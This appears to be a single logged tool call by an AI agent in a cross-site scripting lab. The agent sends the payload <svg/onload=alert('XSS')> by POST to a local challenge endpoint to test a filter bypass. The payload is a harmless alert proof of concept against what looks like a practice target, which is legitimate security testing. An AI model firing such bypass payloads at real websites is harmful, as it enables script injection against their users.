# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify svg/onload bypass and XSS execution","directly_call_identifier":"xss25_svg_onload_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"POST","post-params":"solution=\u003csvg/onload=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"identifier":"xss25_svg_onload_payload","next_movements":[{"content":"验证含大写XSS的Payload反射与执行","id":"xss_payload_validation","op":"doing"}]}
```

